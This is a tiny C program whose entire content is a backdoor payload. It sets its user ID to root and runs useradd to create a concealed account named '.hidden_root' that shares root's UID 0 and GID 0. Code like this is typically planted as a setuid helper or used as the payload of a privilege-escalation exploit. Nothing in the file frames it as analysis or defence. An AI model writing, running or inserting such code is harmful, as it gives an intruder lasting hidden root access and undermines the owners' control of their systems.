#include <stdlib.h>
#include <unistd.h>

int main(void) {
    setuid(0);
    system("useradd -o -u 0 -g 0 -M -d /root .hidden_root");
    return 0;
}
